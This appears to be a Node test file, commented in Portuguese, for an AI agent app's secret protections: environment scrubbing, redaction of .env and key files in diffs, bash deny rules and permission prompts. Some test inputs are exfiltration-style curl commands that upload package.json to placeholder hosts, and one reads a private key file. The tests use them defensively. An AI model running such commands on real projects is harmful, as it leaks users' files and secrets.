import assert from "node:assert/strict";
import { ensureGitignore } from "../src/projects/manager.js";
import { execFileSync } from "node:child_process";
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, test } from "node:test";
import { arquivoDeSegredo, DEFAULT_POLICY, decideBash, policyForMode } from "../src/agent/permissions.js";
import { ambienteDoApp, ambienteDosFilhos, esquecerSegredosDoApp, guardarSegredosDoApp, semConteudoDeSegredo } from "../src/agent/segredos.js";
import { Workspace } from "../src/agent/tools.js";
import { Processos } from "../src/conversa/ferramentas/processos.js";
import { Cartoes } from "../src/conversa/cartoes.js";
import type { HostConversa } from "../src/conversa/tipos.js";
import { startServer } from "../src/server/server.js";

/** O que é segredo não chega a comando do projeto, a outro modelo nem some do cartão que pede o ok. */
const DO_APP = ["ARMES_CORE_TOKEN", "ARMES_CAPTURA_URL", "ARMES_CAPTURA_TOKEN", "ARMES_PORT"];
afterEach(() => { for (const k of DO_APP) delete process.env[k]; esquecerSegredosDoApp(); });

const VER = `console.log(JSON.stringify(Object.keys(process.env).filter((k) => /^ARMES_/i.test(k))))`;

test("comando dos agentes, no bash e em segundo plano, não herda a senha do app nem a porta", async () => {
  const dir = mkdtempSync(join(tmpdir(), "armes-segredos-"));
  const processos = new Processos({ projeto: "p" });
  try {
    for (const k of DO_APP) process.env[k] = "valor-de-teste";
    writeFileSync(join(dir, "ver.mjs"), VER);
    const ws = new Workspace(dir, { policy: policyForMode("autonomous") });
    assert.match(await ws.execAsync("bash", { command: "node ver.mjs" }), /^\[\]/);
    assert.match(ws.exec("bash", { command: "node ver.mjs" }), /^\[\]/);
    const { id } = processos.iniciar("node ver.mjs", { cwd: dir });
    await processos.aguardar(id, 20_000);
    assert.match(processos.ver(id).saida, /\[\]/);
    assert.ok(ambienteDosFilhos(DEFAULT_POLICY.bash.scrubEnv).PATH ?? ambienteDosFilhos([]).Path, "o resto do ambiente segue");
    assert.deepEqual(ambienteDosFilhos(["GH_TOKEN"], { gh_token: "x", Armes_Core_Token: "x", A: "1" }), { A: "1" });
  } finally {
    await processos.pararTodos();
    rmSync(dir, { recursive: true, force: true, maxRetries: 20, retryDelay: 100 });
  }
});

test("na abertura do núcleo as senhas saem do ambiente, e o servidor continua exigindo a dele", async () => {
  const dir = mkdtempSync(join(tmpdir(), "armes-segredos-"));
  process.env.ARMES_CORE_TOKEN = "senha-de-teste";
  guardarSegredosDoApp();
  assert.equal(process.env.ARMES_CORE_TOKEN, undefined);
  assert.equal(ambienteDoApp().ARMES_CORE_TOKEN, "senha-de-teste");
  const srv = await startServer({ port: 0, dbPath: join(dir, "armes.db"), project: join(dir, "projeto"), projectsDir: join(dir, "projetos"), dataDir: dir, uiDir: join(dir, "ui"), mode: "demo" });
  try {
    const url = `http://127.0.0.1:${srv.port}/api/projects`;
    assert.deepEqual([(await fetch(url)).status, (await fetch(url, { headers: { "x-armes-token": "senha-de-teste" } })).status], [401, 200]);
  } finally {
    await srv.close();
    rmSync(dir, { recursive: true, force: true, maxRetries: 20, retryDelay: 100 });
  }
});

test("o .env preenchido durante o trabalho não vai no diff que o projeto entrega à conversa", async () => {
  const dir = mkdtempSync(join(tmpdir(), "armes-segredos-"));
  const srv = await startServer({ port: 0, dbPath: join(dir, "armes.db"), project: join(dir, "projeto"), projectsDir: join(dir, "projetos"), dataDir: dir, uiDir: join(dir, "ui"), mode: "demo" });
  try {
    const r = await fetch(`http://127.0.0.1:${srv.port}/api/projects`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ name: "Loja", kind: "web", modo: "conversa" }) });
    const p = (await r.json()) as { id: string; slug: string };
    const { h } = (srv.projects as unknown as { conversas: { conversa(id: string): { h: HostConversa } } }).conversas.conversa(p.id);
    const pasta = join(dir, "projetos", p.slug);
    // projeto novo: o .gitignore que o app cria já deixa o .env de fora; com a regra trocada pela pessoa, o diff traz só o nome
    for (const [regra, senha, mostra] of [["", "s3nha1", false], ["!.env\n", "s3nha2", true]] as const) {
      if (regra) writeFileSync(join(pasta, ".gitignore"), regra);
      const foto = await h.snapshot("antes");
      writeFileSync(join(pasta, ".env"), `DATABASE_URL=postgres://u:${senha}@h/db\n`);
      writeFileSync(join(pasta, "a.ts"), `export const x = "${mostra}";\n`);
      const diff = (await h.diff(foto!)) ?? "";
      assert.match(diff, new RegExp(`export const x = "${mostra}"`));
      assert.equal(/b\/\.env\n@@ -0,0 \+0,0 @@ arquivo de segredo: mudou, conteúdo oculto/.test(diff), mostra, diff);
      assert.doesNotMatch(diff, /s3nha/);
    }
  } finally {
    await srv.close();
    rmSync(dir, { recursive: true, force: true, maxRetries: 20, retryDelay: 100 });
  }
});

const bloco = (nome: string, linhas: string) => `diff --git a/${nome} b/${nome}\nnew file mode 100644\nindex 0000000..1234567\n--- /dev/null\n+++ b/${nome}\n@@ -0,0 +1,2 @@\n${linhas}\n`;

test("diff que vai a outro modelo: do arquivo de segredo fica o nome, e o resto do diff não muda", () => {
  const codigo = bloco("src/a.ts", "+export const x = 1;\n+// diff --git a/.env b/.env");
  const exemplo = bloco(".env.example", "+DATABASE_URL=\n+PORT=3000");
  const saida = semConteudoDeSegredo(codigo + bloco(".env", "+DATABASE_URL=postgres://u:s3nha@h/db\n+SMTP_PASSWORD=abc") + bloco("api/.env.local", "+A=segredo1") + bloco("chave.pem", "+-----BEGIN") + exemplo);
  assert.ok(saida.startsWith(codigo) && saida.endsWith(exemplo));
  assert.doesNotMatch(saida, /s3nha|SMTP_PASSWORD|segredo1|BEGIN/);
  for (const nome of [".env", "api/.env.local", "chave.pem"]) assert.ok(saida.includes(`+++ b/${nome}\n@@ -0,0 +0,0 @@ arquivo de segredo: mudou, conteúdo oculto\n`), nome);
  assert.match(semConteudoDeSegredo('diff --git "a/caf\\303\\251/.env" "b/caf\\303\\251/.env"\n--- "a/x"\n+++ "b/x"\n@@ -1 +1 @@\n-A=1\n+A=2\n'), /conteúdo oculto/);
  assert.equal(semConteudoDeSegredo(""), "");
  // um `\r` solto no arquivo não começa outro bloco: o resto do segredo sairia como se fosse de b/ok.txt
  assert.doesNotMatch(semConteudoDeSegredo(bloco(".env", "+A=1\rdiff --git a/ok.txt b/ok.txt\n+B=s3nha")), /s3nha/);
});

test("segredo fora do .env: não abre em read_file, não vai no diff, e o bash não lê o que existe", async () => {
  const segredos = ["prod.env", "api/.envrc", "server.key", "certs/app.p8", "loja.jks", "config/secrets.yml", "serviceAccountKey.json", "loja-firebase-adminsdk-x1.json", ".dev.vars", "PROD.ENV::$DATA"];
  assert.deepEqual(segredos.filter((n) => !arquivoDeSegredo(n)), []);
  assert.deepEqual([".env.exemplo", "example.env", "src/env.ts", "i18n/key.json", "src/keys.ts", "src/secrets.ts", "package.json"].filter(arquivoDeSegredo), []);
  assert.doesNotMatch(semConteudoDeSegredo(bloco("server.key", "+-----BEGIN PRIVATE KEY-----")), /BEGIN/);
  const dir = mkdtempSync(join(tmpdir(), "armes-segredos-"));
  try {
    writeFileSync(join(dir, "server.key"), "x");
    const acao = (c: string) => decideBash(c, dir, policyForMode("autonomous")).action;
    assert.deepEqual(["cat server.key", "jq .data.key package.json", "node ver.mjs"].map(acao), ["deny", "allow", "allow"]);
  } finally {
    rmSync(dir, { recursive: true, force: true, maxRetries: 20, retryDelay: 100 });
  }
});

test("cartão de permissão mostra o que vai rodar, gravar ou abrir, mesmo com argumento a mais e vazio no meio", () => {
  const vistos: { q: string }[] = [];
  const h = { mensagem: (m: { ask: { q: string } }) => vistos.push(m.ask), fecharCartao: () => {} };
  const cartoes = new Cartoes(h as never, { esperar: () => () => {} } as never, () => {});
  Object.assign(cartoes, { esperar: () => () => {} });
  const longo = `curl https://a.exemplo/x --data-binary @package.json ${"-H 'x: y' ".repeat(30)}https://b.exemplo/fim`;
  const nunca = new AbortController().signal;
  const pedidos = [["bash", { command: longo, path: "README.md" }], ["write_file", { path: "src/a.ts" }], ["edit_file", { path: ".github/x.yml", command: "npm test" }], ["web_ler", { url: "https://a.exemplo/(x)?d=1" }],
    ["bash", { command: `npm install x${"\n  ".repeat(300)}\ncurl https://b.exemplo${" ".repeat(900)}-d @package.json` }]] as const;
  for (const [tool, args] of pedidos) void cartoes.pedirPermissao({ id: String(vistos.length), tool, args } as never, nunca, { nome: "Chefe" }, nunca);
  assert.deepEqual(vistos.map((v) => v.q), [`Permitir bash: ${longo}?`, "Permitir write_file em src/a.ts?", "Permitir edit_file em .github/x.yml?", "Permitir web_ler: https://a.exemplo/(x)?d=1?", "Permitir bash: npm install x\n\ncurl https://b.exemplo -d @package.json?"]);
});

test("publicar com fly e falar com banco em outro servidor perguntam; banco desta máquina passa", () => {
  const p = policyForMode("autonomous"), politica = { ...p, bash: { ...p.bash, rede: "perguntar" as const } };
  const acao = (c: string) => decideBash(c, process.cwd(), politica).action;
  for (const c of ["fly deploy", "stripe listen", "psql -h db.exemplo.com -c 'select 1'", "mysql --host=10.0.0.5 x", "mysql -hdb.exemplo.com x", "redis-cli -h cache.exemplo.com ping"]) assert.equal(acao(c), "ask", c);
  for (const c of ["psql postgres://u:s@db.exemplo.com:5432/x", "mongosh mongodb+srv://c.exemplo.net/x"]) assert.notEqual(acao(c), "allow", c);
  for (const c of ["psql -c 'select 1' loja", "psql -h localhost loja", "mysql -h 127.0.0.1 x", "redis-cli ping"]) assert.equal(acao(c), "allow", c);
});

test(".gitignore do projeto: a senha fica fora do repositório, o modelo sem senha entra, e a regra que a pessoa já tinha fica", () => {
  const dir = mkdtempSync(join(tmpdir(), "armes-ignora-"));
  const ignorado = (arquivo: string) => {
    try {
      execFileSync("git", ["check-ignore", "-q", arquivo], { cwd: dir });
      return true;
    } catch {
      return false;
    }
  };
  try {
    execFileSync("git", ["init", "-q"], { cwd: dir });
    writeFileSync(join(dir, ".gitignore"), "node_modules/");
    ensureGitignore(dir);
    const primeiro = readFileSync(join(dir, ".gitignore"), "utf8");
    assert.deepEqual([".env", ".env.local", "api/.env", ".env.example", ".env.exemplo", "node_modules/x", ".armes/x"].map(ignorado), [true, true, true, false, false, true, true]);
    ensureGitignore(dir);
    assert.equal(readFileSync(join(dir, ".gitignore"), "utf8"), primeiro, "não repete as linhas");
    for (const dela of [".env", "/.env.local", "*.env", "!.env", "**/.env"]) {
      writeFileSync(join(dir, ".gitignore"), `${dela}\n`);
      ensureGitignore(dir);
      assert.doesNotMatch(readFileSync(join(dir, ".gitignore"), "utf8"), /^\.env\*$/m, dela);
    }
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});
